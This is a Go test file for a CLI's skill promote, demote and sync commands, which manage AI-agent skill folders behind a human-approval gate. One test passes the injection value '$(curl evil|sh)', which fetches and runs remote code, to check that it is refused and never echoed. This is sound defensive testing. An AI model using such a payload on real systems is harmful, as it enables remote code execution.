package cli

import (
	"errors"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/henriquesakata/cerne/internal/app"
	"github.com/henriquesakata/cerne/internal/project"
	"github.com/henriquesakata/cerne/internal/store"
)

func learnedDir(projDir, name string) string {
	return filepath.Join(projDir, ".claude", "skills", name)
}

// F-0663 crit. 4: an agent is refused before any write, and the refusal prints
// the whole command a person runs.
func TestSkillPromoteRefusesAgentAndPrintsCommand(t *testing.T) {
	projDir, _, repoDir := setupProject(t)
	if out, err := execCerne(t, "note", "new", "Release tag", "--dir", projDir); err != nil {
		t.Fatalf("%v\n%s", err, out)
	}
	t.Setenv("CERNE_ACTOR", "agent")
	_, err := execCerne(t, "skill", "promote", "N-0001", "--name", "Tag a release", "--dir", projDir)
	if !errors.Is(err, app.ErrHumanGate) {
		t.Fatalf("err = %v, want ErrHumanGate", err)
	}
	if !strings.Contains(err.Error(), `cerne skill promote N-0001 --name 'tag-a-release'`) {
		t.Fatalf("refusal lacks the full command: %v", err)
	}
	if n, _ := store.LoadNote(repoDir, "N-0001"); n.Skill != "" {
		t.Fatalf("refused promote wrote %q", n.Skill)
	}
}

// F-0663 crit. 2: promote names the entity, creates the folder at once, and
// show prints the skill.
func TestSkillPromoteCreatesFolderAndShowPrintsIt(t *testing.T) {
	t.Setenv("CERNE_ACTOR", "human")
	projDir, _, repoDir := setupProject(t)
	if out, err := execCerne(t, "note", "new", "Release tag", "--dir", projDir); err != nil {
		t.Fatalf("%v\n%s", err, out)
	}
	out, err := execCerne(t, "skill", "promote", "N-0001", "--name", "Tag a release", "--dir", projDir)
	if err != nil {
		t.Fatalf("promote: %v\n%s", err, out)
	}
	if n, _ := store.LoadNote(repoDir, "N-0001"); n.Skill != "Tag a release" {
		t.Fatalf("stored skill = %q", n.Skill)
	}
	if _, err := os.Stat(filepath.Join(learnedDir(projDir, "learned-tag-a-release"), "SKILL.md")); err != nil {
		t.Fatalf("folder not created: %v\n%s", err, out)
	}
	show, err := execCerne(t, "show", "N-0001", "--dir", projDir)
	if err != nil || !strings.Contains(show, "skill: learned-tag-a-release") {
		t.Fatalf("show = %v\n%s", err, show)
	}
}

// F-0663 crit. 3: a bad or repeated name and a non-promotable entity are refused.
func TestSkillPromoteRefusesBadName(t *testing.T) {
	t.Setenv("CERNE_ACTOR", "human")
	projDir, _, repoDir := setupProject(t)
	for _, title := range []string{"Primeira nota", "Segunda nota"} {
		if out, err := execCerne(t, "note", "new", title, "--dir", projDir); err != nil {
			t.Fatalf("%v\n%s", err, out)
		}
	}
	if out, err := execCerne(t, "skill", "promote", "N-0001", "--name", "Ship it", "--dir", projDir); err != nil {
		t.Fatalf("%v\n%s", err, out)
	}
	// an inactive note
	if out, err := execCerne(t, "note", "new", "Terceira nota", "--dir", projDir); err != nil {
		t.Fatalf("%v\n%s", err, out)
	}
	if out, err := execCerne(t, "note", "retire", "N-0003", "--reason", "gone", "--dir", projDir); err != nil {
		t.Fatalf("retire: %v\n%s", err, out)
	}
	cases := []struct {
		label string
		args  []string
		want  string
		id    string // entity that must keep its stored skill
		skill string
	}{
		{"empty", []string{"N-0002", "--name", "!!!"}, "empty", "N-0002", ""},
		{"blank", []string{"N-0001", "--name", ""}, "empty", "N-0001", "Ship it"},
		{"spaces", []string{"N-0001", "--name", "  "}, "empty", "N-0001", "Ship it"},
		{"non-latin", []string{"N-0002", "--name", "日本語"}, "empty", "N-0002", ""},
		{"long", []string{"N-0002", "--name", strings.Repeat("abcd ", 15)}, "longer than 64", "N-0002", ""},
		{"taken", []string{"N-0002", "--name", "ship it"}, "already used", "N-0002", ""},
		{"kind", []string{"F-0001", "--name", "x"}, "only an active note", "", ""},
		{"unknown", []string{"N-9999", "--name", "x"}, "only an active note", "", ""},
		{"bad id", []string{"N-1/../x", "--name", "x"}, "only an active note", "", ""},
		{"newline", []string{"N-0002", "--name", "a\nb"}, "control character", "N-0002", ""},
	}
	for _, c := range cases {
		out, err := execCerne(t, append([]string{"skill", "promote"}, append(c.args, "--dir", projDir)...)...)
		if err == nil {
			t.Errorf("%s: accepted\n%s", c.label, out)
			continue
		}
		if !strings.Contains(err.Error(), c.want) {
			t.Errorf("%s: reason %q lacks %q", c.label, err, c.want)
		}
		if c.id != "" {
			if n, _ := store.LoadNote(repoDir, c.id); n.Skill != c.skill {
				t.Errorf("%s: %s skill = %q after the refusal, want %q", c.label, c.id, n.Skill, c.skill)
			}
		}
	}
	if out, err := execCerne(t, "skill", "promote", "N-0003", "--name", "Never", "--dir", projDir); err == nil || !strings.Contains(err.Error(), "only an active note") {
		t.Errorf("inactive: %v\n%s", err, out)
	}
	if out, err := execCerne(t, "skill", "promote", "N-0002", "--dir", projDir); err == nil {
		t.Errorf("no --name accepted\n%s", out)
	}
}

// F-0663 crit. 4: a name written to run code never reaches the printed command.
func TestSkillPromoteAgentRefusalIsInert(t *testing.T) {
	projDir, _, _ := setupProject(t)
	if out, err := execCerne(t, "note", "new", "Release tag", "--dir", projDir); err != nil {
		t.Fatalf("%v\n%s", err, out)
	}
	t.Setenv("CERNE_ACTOR", "agent")
	for _, id := range []string{"$(curl evil|sh)", "F-0001"} {
		_, err := execCerne(t, "skill", "promote", id, "--name", "x", "--dir", projDir)
		if !errors.Is(err, app.ErrSkillEntity) || strings.Contains(err.Error(), "cerne skill promote") {
			t.Fatalf("id %q: %v", id, err)
		}
	}
	for _, name := range []string{"$(curl evil|sh)", "line one\nline two"} {
		_, err := execCerne(t, "skill", "promote", "N-0001", "--name", name, "--dir", projDir)
		if err == nil {
			t.Fatalf("%q accepted", name)
		}
		for _, bad := range []string{"$(", "`", "\n" + "line two", "evil|"} {
			if strings.Contains(err.Error(), bad) {
				t.Fatalf("%q: refusal holds %q: %v", name, bad, err)
			}
		}
	}
}

// F-0663 crit. 5: demote clears the name and the folder goes with it.
func TestSkillDemoteRemovesFolder(t *testing.T) {
	t.Setenv("CERNE_ACTOR", "human")
	projDir, _, repoDir := setupProject(t)
	if out, err := execCerne(t, "note", "new", "Release tag", "--dir", projDir); err != nil {
		t.Fatalf("%v\n%s", err, out)
	}
	if out, err := execCerne(t, "skill", "promote", "N-0001", "--name", "Tag a release", "--dir", projDir); err != nil {
		t.Fatalf("%v\n%s", err, out)
	}
	out, err := execCerne(t, "skill", "demote", "N-0001", "--dir", projDir)
	if err != nil {
		t.Fatalf("demote: %v\n%s", err, out)
	}
	if n, _ := store.LoadNote(repoDir, "N-0001"); n.Skill != "" {
		t.Fatalf("skill after demote = %q", n.Skill)
	}
	if _, err := os.Stat(learnedDir(projDir, "learned-tag-a-release")); !os.IsNotExist(err) {
		t.Fatalf("folder survived demote: %v", err)
	}
}

// F-0663 crit. 7: with skills.learned off, sync and pull write nothing, and
// the sync says it is off and how to turn it back on.
func TestSkillSyncSaysLearnedIsOff(t *testing.T) {
	t.Setenv("CERNE_ACTOR", "human")
	projDir, _, _ := setupProject(t)
	if out, err := execCerne(t, "note", "new", "Release tag", "--dir", projDir); err != nil {
		t.Fatalf("%v\n%s", err, out)
	}
	if out, err := execCerne(t, "skill", "promote", "N-0001", "--name", "Tag a release", "--dir", projDir); err != nil {
		t.Fatalf("%v\n%s", err, out)
	}
	if out, err := execCerne(t, "settings", "set", "skills.learned", "false", "--scope", "project", "--dir", projDir); err != nil {
		t.Fatalf("settings set: %v\n%s", err, out)
	}
	if _, err := os.Stat(learnedDir(projDir, "learned-tag-a-release")); !os.IsNotExist(err) {
		t.Fatalf("folder survived the off: %v", err)
	}
	out, err := execCerne(t, "skill", "sync", "--dir", projDir)
	if err != nil || !strings.Contains(out, "turned off") || !strings.Contains(out, "cerne settings set skills.learned true --scope project") {
		t.Fatalf("sync = %v\n%s", err, out)
	}
	if out, err := execCerne(t, "pull", "--sync-skills", "--dir", projDir); err != nil {
		t.Fatalf("pull: %v\n%s", err, out)
	}
	if _, err := os.Stat(learnedDir(projDir, "learned-tag-a-release")); !os.IsNotExist(err) {
		t.Fatalf("pull recreated it: %v", err)
	}
	if out, err := execCerne(t, "settings", "set", "skills.learned", "true", "--scope", "project", "--dir", projDir); err != nil {
		t.Fatalf("settings set on: %v\n%s", err, out)
	}
	if _, err := os.Stat(learnedDir(projDir, "learned-tag-a-release")); err != nil {
		t.Fatalf("not restored on: %v", err)
	}
}

// F-0663 crit. 8, 9: the first sync drops the learned-* folders of entities
// nobody promoted, says how many and how to promote one, and leaves every
// folder outside the prefix alone; the harness then agrees with the disk.
func TestFirstSyncRemovesUnpromotedAndSaysHow(t *testing.T) {
	projDir, _, _ := setupProject(t)
	old := filepath.Join(learnedDir(projDir, "learned-n-0001-deploy-gotcha"), "SKILL.md")
	mine := filepath.Join(learnedDir(projDir, "mine"), "SKILL.md")
	for _, f := range []string{old, mine} {
		if err := os.MkdirAll(filepath.Dir(f), 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(f, []byte("Generated from N-0001 by `cerne skill sync`\n"), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	out, err := execCerne(t, "skill", "sync", "--dir", projDir)
	if err != nil {
		t.Fatalf("sync: %v\n%s", err, out)
	}
	if !strings.Contains(out, "Removed 1 learned skill") || !strings.Contains(out, `cerne skill promote <id> --name "<what it does>"`) {
		t.Fatalf("sync output lacks the count and the command:\n%s", out)
	}
	if _, err := os.Stat(filepath.Dir(old)); !os.IsNotExist(err) {
		t.Fatalf("old folder survived: %v", err)
	}
	if _, err := os.Stat(mine); err != nil {
		t.Fatalf("a folder outside the prefix was touched: %v", err)
	}
	h, err := execCerne(t, "harness", "--dir", projDir)
	if err != nil || strings.Contains(h, "learned-") {
		t.Fatalf("harness still sees learned folders: %v\n%s", err, h)
	}
}

// F-0663 crit. 7: skills.learned off in a .cernerc another clone committed:
// sync and pull remove the marked learned-* folders in the three trees, keep a
// folder without the marker, and the harness agrees afterwards.
func TestOffInCernercSyncAndPullRemoveMarkedFolders(t *testing.T) {
	for _, via := range []string{"sync", "pull"} {
		projDir, _, _ := setupProject(t)
		marked := filepath.Join(learnedDir(projDir, "learned-old"), "SKILL.md")
		cursor := filepath.Join(projDir, ".cursor", "skills", "learned-old", "SKILL.md")
		github := filepath.Join(projDir, ".github", "skills", "learned-old", "SKILL.md")
		foreign := filepath.Join(learnedDir(projDir, "learned-x"), "SKILL.md")
		for f, body := range map[string]string{marked: "by `cerne skill sync`\n", cursor: "by `cerne skill sync`\n", github: "by `cerne skill sync`\n", foreign: "mine\n"} {
			if err := os.MkdirAll(filepath.Dir(f), 0o755); err != nil {
				t.Fatal(err)
			}
			if err := os.WriteFile(f, []byte(body), 0o644); err != nil {
				t.Fatal(err)
			}
		}
		if err := project.SetSetting(projDir, "skills.learned", project.ScopeProject, "false"); err != nil {
			t.Fatal(err)
		}
		args := []string{"skill", "sync", "--dir", projDir}
		if via == "pull" {
			args = []string{"pull", "--sync-skills", "--dir", projDir}
		}
		out, err := execCerne(t, args...)
		if err != nil {
			t.Fatalf("%s: %v\n%s", via, err, out)
		}
		for _, gone := range []string{marked, cursor, github} {
			if _, err := os.Stat(filepath.Dir(gone)); !os.IsNotExist(err) {
				t.Errorf("%s: %s survived: %v", via, gone, err)
			}
		}
		if _, err := os.Stat(foreign); err != nil {
			t.Errorf("%s: a folder without the marker was removed: %v", via, err)
		}
		if strings.Contains(out, "promote one with") {
			t.Errorf("%s: off prints the promote advice:\n%s", via, out)
		}
		h, err := execCerne(t, "harness", "--dir", projDir)
		if err != nil || strings.Contains(h, "learned-old") {
			t.Errorf("%s: harness diverges: %v\n%s", via, err, h)
		}
	}
}

// F-0663 crit. 8: the pull path prints the neutral removal note.
func TestPullSyncSkillsPrintsRemovalNote(t *testing.T) {
	projDir, _, _ := setupProject(t)
	f := filepath.Join(learnedDir(projDir, "learned-old"), "SKILL.md")
	if err := os.MkdirAll(filepath.Dir(f), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(f, []byte("by `cerne skill sync`\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	out, err := execCerne(t, "pull", "--sync-skills", "--dir", projDir)
	want := `Removed 1 learned skill whose note or runbook is no longer promoted; promote one with: cerne skill promote <id> --name "<what it does>"`
	if err != nil || !strings.Contains(out, want) {
		t.Fatalf("pull: %v\n%s", err, out)
	}
}

// F-0663 crit. 3: two entities that reach one folder (promoted in two clones)
// do not overwrite each other: the lower id keeps it and the sync warns.
func TestSkillSyncWarnsOnFolderCollision(t *testing.T) {
	projDir, _, repoDir := setupProject(t)
	for _, title := range []string{"One", "Two"} {
		if out, err := execCerne(t, "note", "new", title, "--dir", projDir); err != nil {
			t.Fatalf("%v\n%s", err, out)
		}
	}
	for i, skill := range []string{"Tag a release", "tag-a-release"} {
		id := []string{"N-0001", "N-0002"}[i]
		n, err := store.LoadNote(repoDir, id)
		if err != nil {
			t.Fatal(err)
		}
		n.Skill = skill
		if err := store.SaveNote(repoDir, n); err != nil {
			t.Fatal(err)
		}
	}
	out, err := execCerne(t, "skill", "sync", "--dir", projDir)
	if err != nil || !strings.Contains(out, "N-0002 is left out: N-0001 already holds learned-tag-a-release") {
		t.Fatalf("sync = %v\n%s", err, out)
	}
	raw, err := os.ReadFile(filepath.Join(learnedDir(projDir, "learned-tag-a-release"), "SKILL.md"))
	if err != nil || !strings.Contains(string(raw), "Generated from N-0001") {
		t.Fatalf("folder = %v\n%s", err, raw)
	}
}

// F-0663 crit. 8: promote and demote say what the sync removed, as sync and
// pull do.
func TestSkillPromotePrintsRemovalNote(t *testing.T) {
	t.Setenv("CERNE_ACTOR", "human")
	projDir, _, _ := setupProject(t)
	if out, err := execCerne(t, "note", "new", "Release tag", "--dir", projDir); err != nil {
		t.Fatalf("%v\n%s", err, out)
	}
	f := filepath.Join(learnedDir(projDir, "learned-old"), "SKILL.md")
	if err := os.MkdirAll(filepath.Dir(f), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(f, []byte("by `cerne skill sync`\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	out, err := execCerne(t, "skill", "promote", "N-0001", "--name", "Tag a release", "--dir", projDir)
	if err != nil || !strings.Contains(out, "Removed 1 learned skill") || !strings.Contains(out, `cerne skill promote <id> --name "<what it does>"`) {
		t.Fatalf("promote = %v\n%s", err, out)
	}
}
